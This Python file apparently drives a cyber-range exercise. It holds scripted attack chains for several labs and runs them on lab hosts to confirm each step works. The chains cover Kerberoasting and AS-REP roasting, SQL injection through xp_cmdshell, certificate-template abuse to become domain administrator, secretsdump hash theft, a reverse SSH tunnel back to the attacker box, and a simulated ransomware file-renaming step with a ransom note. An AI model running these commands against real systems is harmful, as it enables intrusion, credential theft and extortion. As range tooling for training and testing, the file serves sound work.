"""Each lab's attack in short commands that a person can type, run for real after the exercise.

``@DC01@`` becomes the address of DC01. A step may keep a part of its output for the steps after it.
"""

from __future__ import annotations

import re
import subprocess

ROCKYOU = "--wordlist=/usr/share/wordlists/rockyou.txt"
PORTAL = 'curl -s -G http://fw01/customer.aspx --data-urlencode "number=x\'; EXEC master..xp_cmdshell \'{}\'--"'
TOKEN = "curl -s http://idp:8080/realms/labforge/protocol/openid-connect/token -d grant_type=password -d client_id=portal -d username=mia.hart -d password={}"
FILES = "smbclient //files/finance -U 'svc-backup%ChangeMeOnce!'"
PROXY = "mkdir -p ~/.proxychains; cp /etc/proxychains-lab.conf ~/.proxychains/proxychains.conf"
NOTE = "echo 'Exercise only. Nothing is encrypted.' > README-RECOVER.txt"
FILES_BACK = ("files", "cd /srv/shares/finance && for f in *.locked; do mv \"$f\" \"${f%.locked}\"; done; rm -f README-RECOVER.txt")
VPN_LOGIN = "sshpass -p admin ssh -o StrictHostKeyChecking=accept-new admin@vpn-edge cat /opt/vpn/ldap.conf"


def rename(before: str = "") -> str:
    return f"for i in 1 2 3 4 5 6 7 8; do {before}{FILES} -c \"rename finance-$i.txt finance-$i.txt.locked\"; done"


# What the exercise left behind and a person would not have. Not part of the records.
FRESH: dict[str, list[tuple[str, str]]] = {
    "basic-ad": [("kali", "rm -f ~/.john/john.pot")],
    "telecom-ad-rts": [("kali", "rm -f ~/.john/john.pot")],
    "red-team-range": [("web01", "pkill -f '[/]tmp/.k -R'"), ("kali", "cp /tmp/shop-run.py ~/shop.py")],
    "edge-breach-to-ransom": [("affiliate", "pkill -f '[1]27.0.0.1:1080'"), FILES_BACK],
    "qilin-affiliate-replay": [FILES_BACK],
}

# (machine, title, command) or (machine, title, command, {name: pattern to keep})
STEPS: dict[str, list[tuple]] = {
    "basic-ad": [
        ("kali", "AS-REP roasting", "impacket-GetNPUsers labforge.local/svc-scan -no-pass -dc-ip @DC01@ -format john -outputfile asrep.txt"),
        ("kali", "crack it", f"john asrep.txt {ROCKYOU}"),
        ("kali", "Kerberoasting", "impacket-GetUserSPNs 'labforge.local/alice:Summer2025!' -dc-ip @DC01@ -request -outputfile tgs.txt"),
        ("kali", "crack it too", f"john tgs.txt {ROCKYOU}"),
        ("kali", "password reuse", "nxc smb DC01 -u it-admin -p Football1"),
        ("kali", "accounts with a service name", "impacket-GetUserSPNs 'labforge.local/alice:Summer2025!' -dc-ip @DC01@"),
    ],
    "red-team-range": [
        ("kali", "scan", "nmap -Pn --open fw01 web01 db01"),
        ("kali", "the script for the hole", "cat shop.py"),
        ("kali", "run a command on the web server", "python3 shop.py 'id; hostname'"),
        ("kali", "read the settings", "python3 shop.py 'cat /opt/shop/db.properties'"),
        ("kali", "read the staff table", "python3 shop.py \"mysql -h db01 -u shop -pShop-Reader-19 -t -e 'SELECT * FROM shop.staff'\""),
        ("kali", "make a key", "ssh-keygen -q -t ed25519 -N '' -f key"),
        ("kali", "allow it on Kali", "mkdir -p ~/.ssh; cat key.pub >> ~/.ssh/authorized_keys; service ssh start"),
        ("kali", "send it to the web server", "python3 shop.py \"echo $(base64 -w0 key) | base64 -d > /tmp/key; chmod 600 /tmp/key; ls -l /tmp/key\""),
        ("kali", "let the web server connect back", "python3 shop.py 'ssh -f -N -R 1080 -i /tmp/key -o StrictHostKeyChecking=no root@kali > /dev/null 2>&1'"),
        ("kali", "use the tunnel", PROXY),
        ("kali", "list the shares", "proxychains4 -q smbclient -L //DC01 -U 'LABFORGE/carol%Spring2025!'"),
        ("kali", "take the project file", "proxychains4 -q smbclient //DC01/Projects -U 'LABFORGE/carol%Spring2025!' -c 'get nightjar.txt'"),
        ("kali", "read it", "cat nightjar.txt"),
        ("fw01", "rules of the firewall", "iptables -S"),
        ("db01", "rules of the database", "iptables -S"),
        ("web01", "the web server reaches the database", "nc -zv -w 3 db01 3306"),
        ("web01", "but not its SSH: blocked", "nc -zv -w 3 db01 22"),
        ("fw01", "the firewall reaches the shop", "nc -zv -w 3 web01 8080"),
        ("fw01", "but not the database: blocked", "nc -zv -w 3 db01 3306"),
    ],
    "telecom-ad-rts": [
        ("kali", "copy the zone", "dig axfr northtel.example @DNS01"),
        ("kali", "run a command through the search", PORTAL.format("whoami")),
        ("kali", "read the script", PORTAL.format("type C:\\Billing\\export.cmd")),
        ("kali", "find the weak template", "certipy-ad find -u svc-billing@labforge.local -p Bill-Export-44 -dc-ip @DC01@ -vulnerable -stdout"),
        ("kali", "number of the domain", "impacket-lookupsid labforge.local/svc-billing:Bill-Export-44@DC01 0", {"SID": r"S-1-5-21-\d+-\d+-\d+"}),
        ("kali", "certificate as administrator", "certipy-ad req -u svc-billing@labforge.local -p Bill-Export-44 -dc-ip @DC01@ -target CA01.labforge.local -ca Northtel-CA"
         " -template NorthtelPartner -upn administrator@labforge.local -sid @SID@-500"),
        ("kali", "log in with it", "certipy-ad auth -pfx administrator.pfx -dc-ip @DC01@", {"HASH": r"[0-9a-f]{32}:[0-9a-f]{32}"}),
        ("kali", "copy the hash of the director", "impacket-secretsdump labforge.local/administrator@DC01 -hashes @HASH@ -just-dc-user dana.reid -just-dc-ntlm -outputfile dana"),
        ("kali", "crack it", f"john dana.ntds --format=NT {ROCKYOU}"),
        ("kali", "read the mailbox", "curl -s -u dana.reid:Princess1 'imap://MAIL01/INBOX;UID=1'"),
        # The Windows machines are left out: in the GitHub test each has an extra open port, 5900.
        ("kali", "scan", "nmap -Pn --open fw01 DNS01 MAIL01"),
        ("fw01", "rules of the firewall", "nft list ruleset"),
    ],
    "edge-breach-to-ransom": [
        ("affiliate", "a short password list", "printf '%s\\n' password vpn2024 cisco admin > words.txt"),
        ("affiliate", "guess the password", "nxc ssh vpn-edge -u admin -p words.txt"),
        ("affiliate", "read the domain login", VPN_LOGIN),
        ("affiliate", "open a tunnel", "sshpass -p admin ssh -f -N -D 1080 admin@vpn-edge"),
        ("affiliate", "use the tunnel", PROXY),
        ("affiliate", "log in to the domain controller", "proxychains4 -q nxc smb lab-dc -u svc-vpn -p 'VpnBind!2024'"),
        ("affiliate", "read the backup script", "proxychains4 -q nxc winrm lab-dc --http-timeout 40 -d labforge.local -u svc-vpn -p 'VpnBind!2024' -x 'type C:\\Scripts\\backup.cmd'"),
        ("affiliate", "rename the files", rename("proxychains4 -q ")),
        ("affiliate", "write a note", NOTE),
        ("affiliate", "leave the note", f"proxychains4 -q {FILES} -c 'put README-RECOVER.txt; ls'"),
        ("affiliate", "scan", "nmap -Pn --open vpn-edge files siem"),
    ],
    "qilin-affiliate-replay": [
        ("affiliate", "read the domain login", VPN_LOGIN),
        ("affiliate", "copy password data", "impacket-secretsdump 'labforge.local/svc-vpn:VpnBind!2024@lab-dc' -just-dc-user krbtgt"),
        ("affiliate", "read the backup script", "nxc winrm lab-dc --http-timeout 40 -d labforge.local -u svc-vpn -p 'VpnBind!2024' -x 'type C:\\Scripts\\backup.cmd'"),
        ("affiliate", "list the shares", "nxc smb files --local-auth -u svc-backup -p 'ChangeMeOnce!' --shares"),
        ("affiliate", "rename the files", rename()),
        ("affiliate", "write a note", NOTE),
        ("affiliate", "leave the note", f"{FILES} -c 'put README-RECOVER.txt; ls'"),
    ],
    "identity-compromise-help-desk": [
        ("operator", "a guess does not work", TOKEN.format("Summer2026")),
        ("idp", "log in as the help desk", "/opt/keycloak/bin/kcadm.sh config credentials --server http://localhost:8080 --realm master --user admin --password 'LabForge!2026'"),
        ("idp", "reset the password", "/opt/keycloak/bin/kcadm.sh set-password -r labforge --username mia.hart --new-password Reset-2026-Now"),
        ("operator", "the new password works", TOKEN.format("Reset-2026-Now") + " | cut -c1-100"),
        ("operator", "it opens the domain too", "nxc smb lab-dc -u mia.hart -p Reset-2026-Now --shares"),
        ("operator", "take the salaries", "smbclient //lab-dc/Finance -U 'LABFORGE/mia.hart%Reset-2026-Now' -c 'get salaries.csv'"),
        ("operator", "read them", "cat salaries.csv"),
    ],
}


def follow(slug: str, on, records, addresses: dict[str, str]) -> None:
    """Run the steps in the home folder. A step that fails is printed; the exercise decides about the lab."""
    for host, command in FRESH.get(slug, []):
        on(host, command)
    kept = dict(addresses)
    for host, title, command, *keep in STEPS.get(slug, []):
        command = re.sub(r"@(\w+)@", lambda m: kept.get(m[1], m[0]), command)
        # Output goes to a file first: a tunnel in the background would keep a pipe open.
        try:
            done = on(host, f"cd ~\n{{\n{command}\n}} > /tmp/follow.out 2>&1 < /dev/null\nrc=$?\ncat /tmp/follow.out\nexit $rc\n")
        except subprocess.TimeoutExpired:
            print(f"CHECK {host}: {title} took too long", flush=True)
            continue
        records.save(host, f"follow {title}", command, done.stdout)
        # The hole writes the command's output into a page that announced another length, so curl always
        # ends with 18 (transfer cut short) although all of the output is there.
        fine = done.returncode == 0 or (done.returncode == 18 and command.startswith("python3 shop.py "))
        if title.endswith(": blocked"):
            fine = done.returncode == 1 and any(word in done.stdout for word in ("timed out", "refused"))
        print("followed" if fine else f"CHECK exit {done.returncode}", f"{host}: {title}", "" if fine else done.stdout[-600:], flush=True)
        for name, pattern in (keep[0] if keep else {}).items():
            if found := re.search(pattern, done.stdout):
                kept[name] = found[0]
